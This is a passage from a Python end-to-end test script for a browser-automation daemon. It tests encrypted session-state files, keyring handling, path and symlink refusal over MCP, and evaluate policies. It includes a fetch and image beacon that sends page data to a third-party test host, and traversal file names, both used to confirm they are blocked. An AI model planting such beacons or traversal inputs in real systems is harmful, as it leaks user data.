        goto(c, sc, f"{origin}/login", lease)
        r.check("033 fixture login ready", title_of(c, sc, "ready") == "ready")

        # ---------- R2 encrypted state file ----------
        saved = call(c, "state", {"space": sc, "lease": lease, "action": "save", "name": "enc.json",
                                  "domains": ["tienda.localhost"], "encrypt": True})
        enc = state_dir / "enc.json"
        r.check("033 R2 encrypted save: v2, key id and source, counts, no values",
                saved.get("encrypted") is True and saved.get("format") == "nautaz.state/v2" and saved.get("keyId")
                and saved.get("keySource") == ("secret-service" if real_keyring else "test-keyring")
                and saved.get("cookies") == 1 and not leaks(json.dumps(saved)), saved)
        r.check("033 R3 name lands in the state folder (0700 folder, 0600 file)",
                enc.is_file() and stat.S_IMODE(enc.stat().st_mode) == 0o600
                and stat.S_IMODE(state_dir.stat().st_mode) == 0o700, saved.get("path"))
        raw = enc.read_text()
        envelope = json.loads(raw)
        r.check("033 R2 nothing of the state is readable in the file",
                envelope.get("format") == "nautaz.state/v2" and envelope["encryption"]["algorithm"] == "AES-256-GCM"
                and not leaks(raw) and "sid" not in raw and "tienda" not in raw and "auth_token" not in raw, list(envelope))
        plain = call(c, "state", {"space": sc, "lease": lease, "action": "save", "name": "plain.json", "domains": ["tienda.localhost"]})
        r.check("033 R2 default stays plain and portable (v1)",
                plain.get("encrypted") is False and json.loads((state_dir / "plain.json").read_text())["format"] == "nautaz.state/v1", plain)
        s_enc = c.create_space()
        before = len(fixture.requests)
        loaded = call(c, "state", {"space": s_enc, "action": "load", "name": "enc.json", "domains": ["tienda.localhost"]})
        r.check("033 R2 load opens the encrypted file", loaded.get("encrypted") is True and loaded.get("cookies") == 1
                and loaded.get("keyId") == saved.get("keyId") and not leaks(json.dumps(loaded)), loaded)
        # A late favicon of another space's page may land meanwhile; seeding is about pages.
        seeded = [q for q in fixture.requests[before:] if q["path"] != "/favicon.ico"]
        r.check("033 R2 seeding sent nothing to the fixture", not seeded, seeded)
        st = c.status(s_enc)
        r.check("033 R1 the seeding page is not left as the space's URL",
                "__nautaz_state__" not in json.dumps(st) and not st.get("url") and not st.get("navigationEvents"), [st.get("url"), st.get("title"), st.get("navigationEvents")])
        # ---------- spec 039 R1: no way back to the seed page ----------
        r.check("039 R1 after state load there is nothing to go back or forward to",
                st.get("canGoBack") is False and st.get("canGoForward") is False,
                [st.get("canGoBack"), st.get("canGoForward")])
        before_back = len(fixture.requests)
        call(c, "back", {"space": s_enc})
        call(c, "forward", {"space": s_enc})
        time.sleep(1.5)
        st = c.status(s_enc)
        after_back = [q for q in fixture.requests[before_back:] if q["path"] != "/favicon.ico"]
        r.check("039 R1 back after state load sends no request to the server",
                not after_back and not any("__nautaz_state__" in q["path"] for q in fixture.requests[before:]),
                fixture.requests[before_back:])
        r.check("039 R1 back after state load stays off the seed page",
                "__nautaz_state__" not in json.dumps(st) and not st.get("url") and st.get("canGoBack") is False,
                [st.get("url"), st.get("canGoBack"), st.get("navigationEvents")])
        c.goto(s_enc, f"{origin}/account")
        acct = json_title(c, s_enc, "acct:")
        r.check("033 R2 the decrypted session is active", acct.get("logged") is True and acct.get("theme") == "dark", acct)
        st = c.status(s_enc)
        r.check("039 R1 the first real page has the history of a fresh space",
                st.get("canGoBack") is True and st.get("url", "").endswith("/account"), [st.get("url"), st.get("canGoBack")])
        before_back = len(fixture.requests)
        call(c, "back", {"space": s_enc})
        time.sleep(1.5)
        st = c.status(s_enc)
        r.check("039 R1 back from the first page goes to about:blank, never to the seed",
                "__nautaz_state__" not in json.dumps(st)
                and not any("__nautaz_state__" in q["path"] for q in fixture.requests[before_back:]),
                [st.get("url"), fixture.requests[before_back:]])
        call(c, "space.close", {"space": s_enc}, ok=None)

        def load_variant(name, mutate, daemon=c):
            data = json.loads(raw)
            mutate(data)
            path = auth / name
            path.write_text(json.dumps(data))
            path.chmod(0o600)
            space = daemon.create_space()
            try:
                return call(daemon, "state", {"space": space, "action": "load", "path": str(path),
                                              "allDomains": True}, ok=False)
            finally:
                call(daemon, "space.close", {"space": space}, ok=None)

        def flip(data):
            text = data["ciphertext"]
            data["ciphertext"] = ("B" if text[0] == "A" else "A") + text[1:]
        e = load_variant("flipped.json", flip)
        r.check("033 R2 a changed ciphertext byte -> STATE_FILE_INVALID", e.get("code") == "STATE_FILE_INVALID", e)
        e = load_variant("header.json", lambda data: data.__setitem__("createdAt", "2030-01-01T00:00:00Z"))
        r.check("033 R2 a changed header -> STATE_FILE_INVALID", e.get("code") == "STATE_FILE_INVALID", e)
        e = load_variant("otherkey.json", lambda data: data["encryption"].__setitem__("keyId", "0123456789abcdef0123456789abcdef"))
        r.check("033 R2 a key id unknown here -> STATE_KEY_UNAVAILABLE naming the cause",
                e.get("code") == "STATE_KEY_UNAVAILABLE" and "not in" in e.get("message", "")
                and e.get("keyId") == "0123456789abcdef0123456789abcdef", e)
        e = load_variant("nobus.json", lambda data: None, daemon=d)
        r.check("033 R2 no Secret Service -> STATE_KEY_UNAVAILABLE naming the cause",
                e.get("code") == "STATE_KEY_UNAVAILABLE" and ("bus" in e.get("message", "") or "Secret Service" in e.get("message", "")), e)
        sd = d.create_space()
        d.goto(sd, f"{origin}/echo")
        e = call(d, "state", {"space": sd, "action": "save", "path": str(auth / "d.json"), "allDomains": True, "encrypt": True}, ok=False)
        r.check("033 R2 encrypted save without a Secret Service -> STATE_KEY_UNAVAILABLE, no file",
                e.get("code") == "STATE_KEY_UNAVAILABLE" and not (auth / "d.json").exists(), e)
        e = call(c, "state", {"space": sc, "action": "load", "name": "enc.json", "allDomains": True, "encrypt": True}, ok=False)
        r.check("033 R2 encrypt is a save option only", e.get("code") == "INVALID_ARGUMENT", e)
        if not real_keyring:
            keys = list((session.root / "test-keyring").glob("*.key"))
            r.check("033 R2 the key lives in the keyring, not in the file",
                    len(keys) == 1 and keys[0].read_text().strip() not in raw, [k.name for k in keys])

        # ---------- spec 039 R2: key status and delete (user only) ----------
        r.check("039 R2 capabilities describe the key actions",
                caps["state"]["encryption"].get("key", {}).get("deleteNeedsConfirm") is True
                and "keyDelete" in caps["state"].get("actions", []) and caps["state"]["encryption"]["key"].get("mcp") is False,
                caps["state"].get("encryption"))
        status_key = call(c, "state", {"action": "keyStatus"})
        key_material = [k.read_text().strip() for k in (session.root / "test-keyring").glob("*.key")] if not real_keyring else []
        r.check("039 R2 keyStatus: present, current id, source, ids only",
                status_key.get("available") is True and status_key.get("present") is True
                and status_key.get("current") == saved.get("keyId")
                and status_key.get("keySource") == ("secret-service" if real_keyring else "test-keyring")
                and status_key.get("label") == "Nautaz state file key"
                and not any(m and m in json.dumps(status_key) for m in key_material), status_key)
        code, cli_status = c.cli("state", {"action": "keyStatus"})
        r.check("039 R2 nautaz cli state keyStatus works without a space",
                code == 0 and cli_status.get("result", {}).get("present") is True, cli_status)
        e = call(c, "state", {"action": "keyStatus", "space": sc}, ok=False)
        r.check("039 R2 key actions take no space", e.get("code") == "INVALID_ARGUMENT", e)
        e = call(c, "state", {"action": "keyDelete", "keyId": saved.get("keyId")}, ok=False)
        r.check("039 R2 keyDelete without confirm -> STATE_KEY_CONFIRM_REQUIRED warning of unreadable files",
                e.get("code") == "STATE_KEY_CONFIRM_REQUIRED" and "cannot be opened" in e.get("message", "")
                and call(c, "state", {"action": "keyStatus"}).get("present") is True, e)
        e = call(c, "state", {"action": "keyDelete", "keyId": "0123456789abcdef0123456789abcdef", "confirm": True}, ok=False)
        r.check("039 R2 keyDelete of an unknown id -> STATE_KEY_NOT_FOUND", e.get("code") == "STATE_KEY_NOT_FOUND", e)
        dead = call(d, "state", {"action": "keyStatus"})
        r.check("039 R2 keyStatus without a Secret Service reports available:false with the cause",
                dead.get("available") is False and dead.get("reason"), dead)

        # ---------- R3 state by name over CLI and MCP ----------
        e = call(c, "state", {"space": sc, "lease": lease, "action": "save", "name": "../escape.json", "allDomains": True}, ok=False)
        r.check("033 R3 name with .. -> STATE_PATH_INVALID", e.get("code") in ("STATE_PATH_INVALID", "INVALID_ARGUMENT"), e)
        direct = call(c, "state", {"space": sc, "lease": lease, "action": "save", "path": str(state_dir / "cli.json"),
                                   "domains": ["tienda.localhost"]})
        r.check("033 R3 an absolute CLI path directly in the state folder is allowed", direct.get("cookies") == 1, direct)
        (state_dir / "nested").mkdir()
        e = call(c, "state", {"space": sc, "lease": lease, "action": "save", "path": str(state_dir / "nested" / "x.json"),
                              "allDomains": True}, ok=False)
        r.check("033 R3 a sub-folder of the state folder stays inside the artifacts base -> STATE_PATH_INVALID",
                e.get("code") == "STATE_PATH_INVALID", e)
        outside = auth / "outside.json"
        outside.write_text(raw)
        (state_dir / "evil.json").symlink_to(outside)
        mcp = Mcp(c)
        try:
            is_error, reply = mcp_tool(mcp, "act", {"action": "state", "space": sc, "lease": lease,
                                               "state": {"action": "save", "name": "mcp.json", "domains": ["tienda.localhost"]}})
            r.check("033 R3 MCP act state save by name", not is_error and reply.get("cookies") == 1
                    and (state_dir / "mcp.json").is_file() and not leaks(json.dumps(reply)), reply)
            s_mcp = c.create_space()
            is_error, reply = mcp_tool(mcp, "act", {"action": "state", "space": s_mcp,
                                               "state": {"action": "load", "name": "mcp.json", "domains": ["tienda.localhost"]}})
            r.check("033 R3 MCP act state load by name into a fresh space",
                    not is_error and reply.get("cookies") == 1 and c.status(s_mcp).get("cookieSessions"), reply)
            call(c, "space.close", {"space": s_mcp}, ok=None)
            for label, state in [
                ("absolute path", {"action": "save", "path": str(auth / "m2.json"), "allDomains": True}),
                ("..", {"action": "save", "name": "../m3.json", "allDomains": True}),
                ("folder", {"action": "save", "name": "nested/m4.json", "allDomains": True}),
            ]:
                is_error, reply = mcp_tool(mcp, "act", {"action": "state", "space": sc, "lease": lease, "state": state})
                r.check(f"033 R3 MCP refuses {label}", is_error, reply)
            r.check("033 R3 nothing written by the refused MCP calls",
                    not (auth / "m2.json").exists() and not (session.root / "artifacts" / "m3.json").exists()
                    and not (state_dir / "nested" / "m4.json").exists())
            s_evil = c.create_space()
            is_error, reply = mcp_tool(mcp, "act", {"action": "state", "space": s_evil,
                                               "state": {"action": "load", "name": "evil.json", "allDomains": True}})
            r.check("033 R3 a symlink in the state folder is refused over MCP",
                    is_error and "STATE_PATH_INVALID" in json.dumps(reply), reply)
            call(c, "space.close", {"space": s_evil}, ok=None)
            for state in ({"action": "keyStatus"}, {"action": "keyDelete", "keyId": saved.get("keyId"), "confirm": True}):
                is_error, reply = mcp_tool(mcp, "act", {"action": "state", "space": sc, "lease": lease, "state": state})
                r.check(f"039 R2 MCP refuses state {state['action']}", is_error and "not available over MCP" in json.dumps(reply), reply)
            r.check("039 R2 the key survives the MCP attempt", call(c, "state", {"action": "keyStatus"}).get("present") is True)
            for key, value in (("state", "deny"), ("evaluate", "main"), ("evaluate", "allow")):
                is_error, reply = mcp_tool(mcp, "act", {"action": "policy", "space": sc, "lease": lease, "policy": {key: value}})
                r.check(f"033 R3 policy.{key} {value} still refused over MCP", is_error and "MCP" in json.dumps(reply), reply)
            pol = c.status(sc).get("policies", {})
            r.check("033 R3 MCP changed no policy", pol.get("evaluate") == "deny" and pol.get("state") == "allow", pol)

            # ---------- R4 world main ----------
            e = call(c, "evaluate", {"space": sc, "lease": lease, "expression": "1", "world": "main"}, ok=False)
            r.check("033 R4 world main with policy deny -> POLICY_DENY", e.get("code") == "POLICY_DENY", e)
            code, opened = c.cli("policy", {"space": sc, "lease": lease, "evaluate": "allow"})
            e = call(c, "evaluate", {"space": sc, "lease": lease, "expression": "1", "world": "main"}, ok=False)
            r.check("033 R4 world main with policy allow -> POLICY_DENY naming main",
                    e.get("code") == "POLICY_DENY" and "main" in e.get("message", ""), e)
            code, opened = c.cli("policy", {"space": sc, "lease": lease, "evaluate": "main"})
            r.check("033 R4 the user sets policy evaluate:main with nautaz cli policy",
                    code == 0 and opened.get("result", {}).get("policies", {}).get("evaluate") == "main", opened)
            res = call(c, "evaluate", {"space": sc, "lease": lease, "expression": "window.app.version()", "world": "main"}, ok=None)
            r.check("033 R4 world main calls the app's own functions",
                    res.get("ok") and res["result"]["result"] == "1.2.3-app" and res["result"]["world"] == "main", res)
            res = call(c, "evaluate", {"space": sc, "lease": lease, "expression": "typeof window.app"}, ok=None)
            r.check("033 R4 the default stays isolated under policy main",
                    res.get("ok") and res["result"]["result"] == "undefined" and res["result"]["world"] == "isolated", res)
            res = call(c, "evaluate", {"space": sc, "lease": lease, "expression": "1", "world": "main", "frame": "f1"}, ok=None)
            r.check("033 R4 world main only on f0", not res.get("ok") and res["error"]["code"] == "INVALID_ARGUMENT", res)
            res = call(c, "evaluate", {"space": sc, "lease": lease, "world": "main",
                                       "expression": "({auth_token: localStorage.getItem('auth_token'), v: window.app.version()})"}, ok=None)
            r.check("033 R4 the main-world result is redacted too",
                    res.get("ok") and res["result"]["result"].get("auth_token") == "[redacted]" and not leaks(json.dumps(res)), res)
            is_error, reply = mcp_tool(mcp, "act", {"action": "evaluate", "space": sc, "lease": lease,
                                               "evaluate": {"expression": "window.app.version()", "world": "main"}})
            r.check("033 R4 MCP act evaluate world main once the user set the three keys",
                    not is_error and reply.get("result") == "1.2.3-app" and reply.get("world") == "main", reply)
        finally:
            mcp.close()
        # B has --allow-evaluate only: policy main refused.
        sb = d.create_space()
        e = call(d, "policy", {"space": sb, "evaluate": "main"}, ok=False)
        r.check("033 R4 policy main without --allow-evaluate-main-world -> EVALUATE_DISABLED naming the flag",
                e.get("code") == "EVALUATE_DISABLED" and "--allow-evaluate-main-world" in e.get("message", ""), e)
        call(d, "policy", {"space": sb, "evaluate": "allow"})
        d.goto(sb, f"{origin}/login")
        e = call(d, "evaluate", {"space": sb, "expression": "1", "world": "main"}, ok=False)
        r.check("033 R4 world main without the process switch -> EVALUATE_DISABLED", e.get("code") == "EVALUATE_DISABLED", e)

        # ---------- R5 recipe: route keeps evaluate from reaching third parties ----------
        s5 = c.create_space()
        l5 = call(c, "space.claim", {"space": s5, "owner": "e2e-033-r5"})["lease"]
        call(c, "policy", {"space": s5, "lease": l5, "evaluate": "allow"})
        goto(c, s5, f"{origin}/echo", l5)
        beacon = ("fetch('%s/collect?leak=' + document.title, {mode: 'no-cors'}).then(() => 'sent', e => 'blocked:' + e.name)"
                  % third_origin)
        res = call(c, "evaluate", {"space": s5, "lease": l5, "expression": beacon, "timeoutMs": 5000}, ok=None)
        r.check("033 R5 control: without routes evaluate reaches the third party",
                res.get("ok") and res["result"]["result"] == "sent" and len(third.hits("/collect")) == 1, [res, len(third.requests)])
        call(c, "policy", {"space": s5, "lease": l5, "routes": "allow"})
        call(c, "route", {"space": s5, "lease": l5, "action": "add", "rule": {"url": f"{origin}/*", "continue": {}}})
        call(c, "route", {"space": s5, "lease": l5, "action": "add", "rule": {"url": "*", "abort": "blockedbyclient"}})
        before = len(third.requests)
        res = call(c, "evaluate", {"space": s5, "lease": l5, "expression": beacon, "timeoutMs": 5000}, ok=None)
        img = call(c, "evaluate", {"space": s5, "lease": l5, "timeoutMs": 5000, "expression":
                                   "new Promise(r => { const i = new Image(); i.onload = () => r('loaded'); i.onerror = () => r('blocked');"
                                   " i.src = '%s/collect?img=1'; })" % third_origin}, ok=None)
        time.sleep(0.5)
        r.check("033 R5 with the recipe the fetch and the image beacon are blocked",
                res.get("ok") and res["result"]["result"].startswith("blocked") and img.get("ok") and img["result"]["result"] == "blocked",
                [res, img])
        r.check("033 R5 the third party received nothing", len(third.requests) == before, third.requests[before:])
        goto(c, s5, f"{origin}/account", l5)
        r.check("033 R5 the own origin still loads", json_title(c, s5, "acct:").get("logged") is False)
        routes = c.status(s5).get("routes", {})
        r.check("033 R5 status.routes counts the aborted hits", routes.get("policy") == "allow" and routes.get("hits", 0) >= 2, routes)

        # ---------- spec 039 R2: deleting the key (test keyring only, never the real one) ----------
        if not real_keyring:
            deleted = call(c, "state", {"action": "keyDelete", "keyId": saved.get("keyId"), "confirm": True})
            r.check("039 R2 keyDelete with confirm deletes the key and names the consequence",
                    deleted.get("deleted") is True and deleted.get("keyId") == saved.get("keyId")
                    and "cannot be opened" in deleted.get("warning", "")
                    and not list((session.root / "test-keyring").glob("*.key")), deleted)
            s_gone = c.create_space()
            e = call(c, "state", {"space": s_gone, "action": "load", "name": "enc.json", "domains": ["tienda.localhost"]}, ok=False)
            r.check("039 R2 a file encrypted with the deleted key -> STATE_KEY_UNAVAILABLE",
                    e.get("code") == "STATE_KEY_UNAVAILABLE" and e.get("keyId") == saved.get("keyId"), e)
            call(c, "space.close", {"space": s_gone}, ok=None)
            after = call(c, "state", {"action": "keyStatus"})
            r.check("039 R2 keyStatus after delete: no key", after.get("present") is False and after.get("current") is None, after)
            again = call(c, "state", {"space": sc, "lease": lease, "action": "save", "name": "enc2.json",
                                      "domains": ["tienda.localhost"], "encrypt": True})
            r.check("039 R2 the next encrypted save creates a new key",
                    again.get("keyId") and again.get("keyId") != saved.get("keyId")
                    and call(c, "state", {"action": "keyStatus"}).get("current") == again.get("keyId"), again)

        # ---------- evidence ----------
        exported = call(c, "evidence", {"space": sc, "action": "export", "lease": lease})
        timeline_path = pathlib.Path(exported.get("timeline") or exported.get("path", ""))
        if timeline_path.is_dir():
            timeline_path = timeline_path / "timeline.json"
        timeline = json.loads(timeline_path.read_text()) if timeline_path.is_file() else {}
        entries = timeline.get("entries", [])
        worlds = [(e.get("data") or {}).get("world") for e in entries if e.get("op") == "evaluate" and e.get("data")]
        r.check("033 R4 evidence records the world of each evaluate", "main" in worlds and "isolated" in worlds, worlds)
        enc_entries = [e for e in entries if e.get("op") == "state" and (e.get("data") or {}).get("encrypted")]
        r.check("033 R2 evidence records the encrypted save with its key id, never key material",
                enc_entries and enc_entries[0]["data"].get("keyId") == saved.get("keyId"), enc_entries[:1])
        r.check("033 no secret in the evidence timeline", not leaks(json.dumps(timeline)), leaks(json.dumps(timeline)))
    finally:
        for daemon in (c, d):
            daemon.shutdown()
        third.close()
    logs = "".join(p.read_text(errors="replace") for p in session.root.glob("serve-[cd].std*"))
    r.check("033 no secret and no key material in the daemon logs", not leaks(logs) and "BEGIN" not in logs, leaks(logs))


if __name__ == "__main__":
    run_gate("storage027", body)
